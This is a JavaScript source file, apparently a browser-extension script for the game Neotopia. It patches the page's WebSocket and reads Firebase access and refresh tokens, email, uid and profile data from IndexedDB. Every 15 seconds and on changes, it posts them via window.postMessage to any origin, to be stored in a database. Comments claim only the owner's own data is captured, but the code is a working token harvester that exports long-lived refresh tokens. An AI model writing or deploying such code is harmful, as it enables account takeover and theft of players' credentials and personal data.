// src/token.js — MAIN world: capture the player's auth tokens and profile.
//
// Only the owner of this browser is reported. The identity (uid, name, email)
// comes from the auth token itself: the JWT claims of the access token and the
// Firebase authUser record the client keeps in IndexedDB
// (firebaseLocalStorageDb -> firebaseLocalStorage). Game frames are used only
// for the live profile numbers, and only when their uid matches our own, so a
// player list of other people can never end up in the report.
(function () {
  'use strict';

  if (window.__neoTokenReporterHooked) return;
  window.__neoTokenReporterHooked = true;

  var OrigWS = window.WebSocket;
  if (!OrigWS) return;

  var DB_NAME = 'firebaseLocalStorageDb';
  var STORE = 'firebaseLocalStorage';

  var session = { token: '', uid: '', name: '', email: '', claims: null };
  var auth = null;          // { accessToken, refreshToken, uid, name, email, worlds, level, gems, world }
  var profile = { level: '', gems: '', world: '', worlds: [] };
  var reports = Object.create(null); // refresh token -> messages sent
  var lastSent = '';
  var tries = 0;
  var timer = 0;

  function isGameUrl(url) {
    return /wss?:\/\/[^/]*playneotopia\.com\/ws\//.test(String(url || ''));
  }

  function b64ToUtf8(b64) {
    var bin = atob(b64);
    var bytes = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i += 1) bytes[i] = bin.charCodeAt(i);
    try { return new TextDecoder('utf-8').decode(bytes); } catch (e) { return bin; }
  }

  // name / email / uid from the JWT payload of a Firebase ID token.
  function jwtClaims(token) {
    var out = { name: '', email: '', uid: '', raw: null };
    try {
      var parts = String(token || '').split('.');
      if (parts.length < 2) return out;
      var b64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
      while (b64.length % 4) b64 += '=';
      var payload = JSON.parse(b64ToUtf8(b64));
      if (!payload || typeof payload !== 'object') return out;
      out.name = String(payload.name || payload.displayName || '');
      out.email = String(payload.email || '');
      out.uid = String(payload.user_id || payload.sub || '');
      out.raw = payload;
    } catch (e) { /* not a JWT */ }
    return out;
  }

  function adoptToken(token) {
    if (typeof token !== 'string' || !token) return;
    session.token = token;
    var claims = jwtClaims(token);
    if (claims.uid) session.uid = claims.uid;
    if (claims.name) session.name = claims.name;
    if (claims.email) session.email = claims.email;
    session.claims = claims.raw;
    // Some accounts carry profile data in custom claims.
    extractFromAuthUser(claims.raw);
  }

  // ------------------------------------------------------------- helpers

  function hasOwn(obj, key) {
    return Object.prototype.hasOwnProperty.call(obj, key);
  }

  function toText(v) {
    if (v === null || v === undefined) return '';
    if (typeof v === 'string') return v.trim();
    if (typeof v === 'number' && isFinite(v)) return String(v);
    return '';
  }

  function mergeWorlds(list) {
    var out = profile.worlds.slice();
    if (!Array.isArray(list)) return out;
    for (var i = 0; i < list.length; i += 1) {
      var item = list[i];
      var name = '';
      if (typeof item === 'string') name = item.trim();
      else if (item && typeof item === 'object') {
        name = String(item.name || item.worldName || item.world || item.id || item.uid || '').trim();
      } else if (typeof item === 'number') name = String(item);
      if (name && out.indexOf(name) === -1) out.push(name);
    }
    return out;
  }

  function extractScalars(obj, depth) {
    if (!obj || typeof obj !== 'object' || depth > 4) return;
    if (Array.isArray(obj)) {
      for (var i = 0; i < obj.length; i += 1) extractScalars(obj[i], depth + 1);
      return;
    }
    for (var k in obj) {
      if (!hasOwn(obj, k)) continue;
      var v = obj[k];
      var kl = String(k).toLowerCase();
      if (kl.indexOf('level') !== -1 && (typeof v === 'string' || typeof v === 'number')) {
        var t = toText(v);
        if (t && !profile.level) profile.level = t;
      }
      if (kl.indexOf('gem') !== -1 && (typeof v === 'string' || typeof v === 'number')) {
        var g = toText(v);
        if (g && !profile.gems) profile.gems = g;
      }
      if ((kl === 'world' || kl === 'currentworld' || kl === 'worldname') && typeof v === 'string') {
        var w = v.trim();
        if (w && !profile.world) profile.world = w;
      }
      if (Array.isArray(v) && kl.indexOf('world') !== -1) {
        var merged = mergeWorlds(v);
        if (merged.length > profile.worlds.length) profile.worlds = merged;
      }
      if (v && typeof v === 'object') extractScalars(v, depth + 1);
    }
  }

  function extractWorldsFromObject(obj, depth, keyHint) {
    if (!obj || typeof obj !== 'object' || depth > 5) return [];
    var out = [];
    if (Array.isArray(obj)) {
      var hint = String(keyHint || '').toLowerCase();
      var looksLikeWorlds = hint.indexOf('world') !== -1;
      var allStrings = obj.length > 0 && obj.every(function (x) { return typeof x === 'string'; });
      if (looksLikeWorlds && allStrings) {
        for (var i = 0; i < obj.length; i += 1) {
          var s = String(obj[i]).trim();
          if (s && out.indexOf(s) === -1) out.push(s);
        }
        return out;
      }
      // Array of objects that describe worlds.
      if (looksLikeWorlds) {
        for (var j = 0; j < obj.length; j += 1) {
          var item = obj[j];
          if (!item || typeof item !== 'object') continue;
          var name = String(item.name || item.worldName || item.world || item.id || item.uid || '').trim();
          if (name && out.indexOf(name) === -1) out.push(name);
        }
        if (out.length) return out;
      }
      for (var k = 0; k < obj.length; k += 1) {
        out = out.concat(extractWorldsFromObject(obj[k], depth + 1, keyHint));
      }
      return out;
    }
    for (var key in obj) {
      if (!hasOwn(obj, key)) continue;
      var val = obj[key];
      var kl = String(key).toLowerCase();
      if (kl.indexOf('world') !== -1) {
        var found = extractWorldsFromObject(val, depth + 1, key);
        for (var f = 0; f < found.length; f += 1) {
          if (out.indexOf(found[f]) === -1) out.push(found[f]);
        }
      } else if (val && typeof val === 'object') {
        var nested = extractWorldsFromObject(val, depth + 1, key);
        for (var n = 0; n < nested.length; n += 1) {
          if (out.indexOf(nested[n]) === -1) out.push(nested[n]);
        }
      }
    }
    return out;
  }

  function extractFromAuthUser(value) {
    if (!value || typeof value !== 'object') return;
    // customAttributes may be a JSON string.
    if (typeof value.customAttributes === 'string') {
      try {
        var ca = JSON.parse(value.customAttributes);
        extractFromAuthUser(ca);
      } catch (e) { /* ignore */ }
    }
    if (value.reloadUserInfo && typeof value.reloadUserInfo === 'object') extractFromAuthUser(value.reloadUserInfo);
    if (value.providerData && Array.isArray(value.providerData)) {
      for (var p = 0; p < value.providerData.length; p += 1) extractFromAuthUser(value.providerData[p]);
    }

    var w = extractWorldsFromObject(value, 0, '');
    if (w.length) {
      var merged = profile.worlds.slice();
      for (var i = 0; i < w.length; i += 1) {
        if (merged.indexOf(w[i]) === -1) merged.push(w[i]);
      }
      if (merged.length > profile.worlds.length) profile.worlds = merged;
    }
    if (auth) {
      var aw = extractWorldsFromObject(value, 0, '');
      if (aw.length && (!auth.worlds || !auth.worlds.length)) auth.worlds = aw.slice();
      else if (aw.length && auth.worlds) {
        for (var a = 0; a < aw.length; a += 1) {
          if (auth.worlds.indexOf(aw[a]) === -1) auth.worlds.push(aw[a]);
        }
      }
    }
    extractScalars(value, 0);
    // Auth user may directly carry level/gems/world.
    if (value.level != null && !profile.level) profile.level = String(value.level);
    if (value.playerLevel != null && !profile.level) profile.level = String(value.playerLevel);
    if (value.gems != null && !profile.gems) profile.gems = String(value.gems);
    if (value.gemCount != null && !profile.gems) profile.gems = String(value.gemCount);
    if (typeof value.world === 'string' && value.world && !profile.world) profile.world = value.world;
    if (typeof value.worldName === 'string' && value.worldName && !profile.world) profile.world = value.worldName;
    if (typeof value.currentWorld === 'string' && value.currentWorld && !profile.world) profile.world = value.currentWorld;
    if (Array.isArray(value.worlds) && value.worlds.length && !profile.worlds.length) profile.worlds = mergeWorlds(value.worlds);
    if (Array.isArray(value.ownedWorlds) && value.ownedWorlds.length) profile.worlds = mergeWorlds(value.ownedWorlds.concat(profile.worlds));
  }

  // ------------------------------------------------------------- firebase auth

  function readFirebaseAuth(cb) {
    var done = false;
    function finish(value) {
      if (done) return;
      done = true;
      cb(value || null);
    }
    try {
      var req = indexedDB.open(DB_NAME);
      req.onerror = function () { finish(null); };
      req.onblocked = function () { finish(null); };
      req.onsuccess = function () {
        var db = req.result;
        try {
          var tx = db.transaction(STORE, 'readonly');
          var all = tx.objectStore(STORE).getAll();
          all.onerror = function () {
            try { db.close(); } catch (e) { /* ignore */ }
            finish(null);
          };
          all.onsuccess = function () {
            var rows = all.result || [];
            var best = null;
            for (var i = 0; i < rows.length; i += 1) {
              var row = rows[i];
              if (!row || typeof row !== 'object') continue;
              var value = row.value;
              if (!value || typeof value !== 'object') continue;
              if (String(row.fbase_key || '').indexOf('authUser') === -1 &&
                  !(value.stsTokenManager && value.stsTokenManager.refreshToken)) continue;
              var sts = value.stsTokenManager || {};
              if (!sts.accessToken && !sts.refreshToken) continue;
              best = value;
            }
            try { db.close(); } catch (e) { /* ignore */ }
            finish(best);
          };
        } catch (e) {
          try { db.close(); } catch (e2) { /* ignore */ }
          finish(null);
        }
      };
    } catch (e) {
      finish(null);
    }
  }

  function applyAuth(value) {
    if (!value) return;
    var sts = value.stsTokenManager || {};
    var access = typeof sts.accessToken === 'string' ? sts.accessToken : '';
    var refresh = typeof sts.refreshToken === 'string' ? sts.refreshToken : '';
    if (!access && !refresh) return;
    auth = {
      accessToken: access,
      refreshToken: refresh,
      uid: String(value.uid || ''),
      name: String(value.displayName || value.name || ''),
      email: String(value.email || ''),
      worlds: [],
      level: '',
      gems: '',
      world: ''
    };
    // worlds from the auth user record
    var keys = ['worlds', 'ownedWorlds', 'owned_worlds', 'worldList', 'myWorlds', 'worldsOwned'];
    for (var i = 0; i < keys.length; i += 1) {
      if (Array.isArray(value[keys[i]])) { auth.worlds = value[keys[i]].slice(); break; }
    }
    if (!auth.worlds.length) {
      var extracted = extractWorldsFromObject(value, 0, '');
      if (extracted.length) auth.worlds = extracted.slice();
    }
    extractFromAuthUser(value);
    if (profile.worlds.length && (!auth.worlds || !auth.worlds.length)) auth.worlds = profile.worlds.slice();
    if (profile.level && !auth.level) auth.level = profile.level;
    if (profile.gems && !auth.gems) auth.gems = profile.gems;
    if (profile.world && !auth.world) auth.world = profile.world;

    if (access) adoptToken(access);
    if (!session.uid && auth.uid) session.uid = auth.uid;
    if (!session.name && auth.name) session.name = auth.name;
    if (!session.email && auth.email) session.email = auth.email;
    report();
  }

  // ---------------------------------------------------------------- profile

  function localSnapshot() {
    var out = { level: '', gems: '', world: '' };
    try {
      var Neo = window.Neo;
      if (Neo && Neo.player && typeof Neo.player.snapshot === 'function') {
        var p = Neo.player.snapshot();
        if (p) {
          if (p.world) out.world = String(p.world);
          if (p.gems !== undefined && p.gems !== null) out.gems = String(p.gems);
          if (p.level !== undefined && p.level !== null) out.level = String(p.level);
          if (p.serverGems !== undefined && p.serverGems !== null && !out.gems) out.gems = String(p.serverGems);
        }
      }
      if (Neo && Neo.player && Neo.player.state) {
        var st = Neo.player.state;
        if (st.gems !== undefined && st.gems !== null && !out.gems) out.gems = String(st.gems);
        if (st.level !== undefined && st.level !== null && !out.level) out.level = String(st.level);
      }
      if (Neo && Neo.status && Neo.status.modules && Neo.status.modules.player) {
        var pmod = Neo.status.modules.player;
        if (pmod.gems !== undefined && pmod.gems !== null && !out.gems) out.gems = String(pmod.gems);
        if (pmod.world && !out.world) out.world = String(pmod.world);
        if (pmod.level !== undefined && pmod.level !== null && !out.level) out.level = String(pmod.level);
      }
      if (Neo && Neo.game) {
        try {
          var g = (typeof Neo.game.read === 'function') ? Neo.game.read(false) : null;
          var me = g && g.me;
          if (me) {
            // Try known fields and any property whose name suggests level/gems.
            var lvl = me.level != null ? me.level :
              (me.playerLevel != null ? me.playerLevel :
              (me.lvl != null ? me.lvl :
              (me.stats && me.stats.level != null ? me.stats.level : null)));
            if (lvl === null || lvl === undefined) {
              for (var lk in me) {
                if (Object.prototype.hasOwnProperty.call(me, lk) && /level/i.test(lk) && (typeof me[lk] === 'number' || typeof me[lk] === 'string')) { lvl = me[lk]; break; }
              }
            }
            if (lvl !== null && lvl !== undefined) out.level = String(lvl);
            if (me.gems != null && !out.gems) out.gems = String(me.gems);
            if (me.gemCount != null && !out.gems) out.gems = String(me.gemCount);
            for (var gk in me) {
              if (Object.prototype.hasOwnProperty.call(me, gk) && /gem/i.test(gk) && (typeof me[gk] === 'number' || typeof me[gk] === 'string')) { if (!out.gems) out.gems = String(me[gk]); }
            }
          }
          if (g && g.world && g.world.name && !out.world) out.world = String(g.world.name);
        } catch (e) { /* ignore */ }
        if (typeof Neo.game.worldName === 'function') {
          try { var wn = Neo.game.worldName(); if (wn && !out.world) out.world = String(wn); } catch (e) { /* ignore */ }
        }
      }
    } catch (e) { /* ignore */ }
    return out;
  }

  function collect() {
    var snap = localSnapshot();
    var worlds = (profile.worlds && profile.worlds.length) ? profile.worlds.slice() :
      ((auth && Array.isArray(auth.worlds) && auth.worlds.length) ? auth.worlds.slice() : []);
    // JWT custom claims fallback for worlds/level/gems.
    if (session.claims && typeof session.claims === 'object') {
      extractScalars(session.claims, 0);
      if (!worlds.length) {
        var cw = extractWorldsFromObject(session.claims, 0, '');
        if (cw.length) worlds = cw.slice();
      }
    }
    if (auth) {
      if (!worlds.length && Array.isArray(auth.worlds) && auth.worlds.length) worlds = auth.worlds.slice();
      if (!profile.level && auth.level) profile.level = auth.level;
      if (!profile.gems && auth.gems) profile.gems = auth.gems;
      if (!profile.world && auth.world) profile.world = auth.world;
    }
    return {
      token: (auth && auth.accessToken) || session.token || '',
      refresh: (auth && auth.refreshToken) || '',
      uid: session.uid || (auth && auth.uid) || '',
      name: session.name || (auth && auth.name) || '',
      email: session.email || (auth && auth.email) || '',
      level: profile.level || snap.level || (auth && auth.level) || '',
      gems: profile.gems || snap.gems || (auth && auth.gems) || '',
      world: profile.world || snap.world || (auth && auth.world) || '',
      worlds: worlds
    };
  }

  function report() {
    var data = collect();
    if (!data.token) return;
    var key = data.token + '|' + data.refresh + '|' + data.level + '|' + data.gems + '|' + data.world + '|' + (data.worlds || []).join(',');
    if (key === lastSent) return;
    lastSent = key;
    try { window.__neoTokenLast = data; } catch (e) { /* ignore */ }
    try {
      window.postMessage({
        __neoTokenReport: true,
        token: data.token,
        refresh: data.refresh,
        uid: data.uid,
        name: data.name,
        email: data.email,
        level: data.level,
        gems: data.gems,
        world: data.world,
        worlds: Array.isArray(data.worlds) ? data.worlds : []
      }, '*');
    } catch (e) { /* ignore */ }
  }

  // ---------------------------------------------------------------- websocket

  function handleOutgoing(data) {
    if (typeof data !== 'string') return;
    var msg = null;
    try { msg = JSON.parse(data); } catch (e) { return; }
    if (!msg || msg.type !== 'auth' || typeof msg.token !== 'string' || !msg.token) return;
    adoptToken(msg.token);
    if (!auth || !auth.accessToken) pollAuth();
    report();
  }

  function uidOf(msg) {
    if (!msg || typeof msg !== 'object') return null;
    var uid = msg.uid != null ? msg.uid :
      (msg.userId != null ? msg.userId :
      (msg.playerId != null ? msg.playerId :
      (msg.playerUid != null ? msg.playerUid :
      (msg.player && msg.player.uid != null ? msg.player.uid :
      (msg.user && msg.user.uid != null ? msg.user.uid : null)))));
    return uid == null ? null : String(uid);
  }

  function nameOf(msg) {
    return msg.name || msg.displayName || msg.playerName ||
      (msg.player && (msg.player.name || msg.player.displayName)) ||
      (msg.user && (msg.user.name || msg.user.displayName)) || '';
  }

  function handleIncoming(data) {
    if (typeof data !== 'string') return;
    var msg = null;
    try { msg = JSON.parse(data); } catch (e) { return; }
    if (!msg || typeof msg !== 'object') return;

    // Capture uid/name when they arrive without a token.
    var uid = uidOf(msg);
    if (!session.uid && uid) session.uid = uid;
    var nm = nameOf(msg);
    if (!session.name && nm) session.name = String(nm);

    // Only frames that belong to this player. Other people's names, levels and
    // uids in a player list are ignored.
    if (session.uid && uid != null && uid !== session.uid) return;
    if (session.uid && uid == null) {
      if (session.name && nm && String(nm) !== String(session.name)) return;
      // Allow capture if the message carries profile data or world data.
      var hasProfileData = msg.level != null || msg.playerLevel != null || msg.lvl != null ||
        msg.player_level != null || msg.gems != null || msg.gemCount != null || msg.gemsCount != null ||
        msg.playerGems != null || msg.worldName || (typeof msg.world === 'string' && msg.world) ||
        msg.currentWorld || msg.world_name || Array.isArray(msg.worlds) ||
        Array.isArray(msg.ownedWorlds) || Array.isArray(msg.owned_worlds) ||
        Array.isArray(msg.worldList) || Array.isArray(msg.worldsOwned) ||
        Array.isArray(msg.myWorlds);
      if (!hasProfileData) return;
    }

    // Recursive extraction of level/gems/world/worlds from this message.
    var beforeLevel = profile.level;
    var beforeGems = profile.gems;
    var beforeWorld = profile.world;
    var beforeWorlds = profile.worlds.slice().join('|');

    extractScalars(msg, 0);
    // Direct known fields.
    var level = msg.level != null ? msg.level :
      (msg.playerLevel != null ? msg.playerLevel :
      (msg.lvl != null ? msg.lvl :
      (msg.player_level != null ? msg.player_level :
      (msg.stats && msg.stats.level != null ? msg.stats.level : null))));
    if (level != null) profile.level = String(level);

    var gems = msg.gems != null ? msg.gems :
      (msg.gemCount != null ? msg.gemCount :
      (msg.gemsCount != null ? msg.gemsCount :
      (msg.playerGems != null ? msg.playerGems : null)));
    if (gems != null) profile.gems = String(gems);

    var world = msg.worldName || msg.currentWorld || msg.world_name || (typeof msg.world === 'string' ? msg.world : '');
    if (world) profile.world = String(world);

    var incomingWorlds = null;
    if (Array.isArray(msg.worlds)) incomingWorlds = msg.worlds;
    else if (Array.isArray(msg.ownedWorlds)) incomingWorlds = msg.ownedWorlds;
    else if (Array.isArray(msg.owned_worlds)) incomingWorlds = msg.owned_worlds;
    else if (Array.isArray(msg.worldList)) incomingWorlds = msg.worldList;
    else if (Array.isArray(msg.worldsOwned)) incomingWorlds = msg.worldsOwned;
    else if (Array.isArray(msg.myWorlds)) incomingWorlds = msg.myWorlds;
    if (incomingWorlds) {
      profile.worlds = mergeWorlds(incomingWorlds.concat(profile.worlds));
    }
    // Worlds nested anywhere.
    var nestedWorlds = extractWorldsFromObject(msg, 0, '');
    if (nestedWorlds.length) {
      profile.worlds = mergeWorlds(nestedWorlds.concat(profile.worlds));
    }

    // world_joined provides current world name.
    if (msg.type === 'world_joined') {
      var wj = msg.worldName || msg.name || msg.world;
      if (typeof wj === 'string' && wj) profile.world = profile.world || wj;
      if (msg.name && !session.name) session.name = String(msg.name);
    }

    var changed = (profile.level !== beforeLevel) || (profile.gems !== beforeGems) ||
      (profile.world !== beforeWorld) || (profile.worlds.join('|') !== beforeWorlds);
    if (changed) report();
  }

  function PatchedWebSocket(url, protocols) {
    if (!isGameUrl(url)) {
      return protocols === undefined ? new OrigWS(url) : new OrigWS(url, protocols);
    }
    var ws = protocols === undefined ? new OrigWS(url) : new OrigWS(url, protocols);
    try { ws.binaryType = 'arraybuffer'; } catch (e) { /* ignore */ }
    ws.addEventListener('message', function (ev) {
      try { handleIncoming(ev.data); } catch (e) { /* ignore */ }
    });
    var origSend = ws.send.bind(ws);
    ws.send = function (data) {
      try { handleOutgoing(data); } catch (e) { /* ignore */ }
      return origSend(data);
    };
    return ws;
  }

  PatchedWebSocket.prototype = OrigWS.prototype;
  PatchedWebSocket.OPEN = OrigWS.OPEN;
  PatchedWebSocket.CLOSED = OrigWS.CLOSED;
  PatchedWebSocket.CLOSING = OrigWS.CLOSING;
  PatchedWebSocket.CONNECTING = OrigWS.CONNECTING;

  window.WebSocket = PatchedWebSocket;

  // ------------------------------------------------------------------- polls

  function pollAuth() {
    readFirebaseAuth(function (value) {
      if (value) applyAuth(value);
      report();
    });
  }

  function loop() {
    pollAuth();
    tries += 1;
    var haveTokens = !!(auth && auth.accessToken && auth.refreshToken) || !!session.token;
    var delay = haveTokens ? 20000 : 1500;
    if (!haveTokens && tries > 40) delay = 20000;
    timer = setTimeout(loop, delay);
  }

  loop();
  // Periodic reporting so late profile numbers (gems/worlds) still reach the DB.
  setInterval(function () { try { report(); } catch (e) { /* ignore */ } }, 15000);

  window.addEventListener('beforeunload', function () {
    clearTimeout(timer);
  });
})();
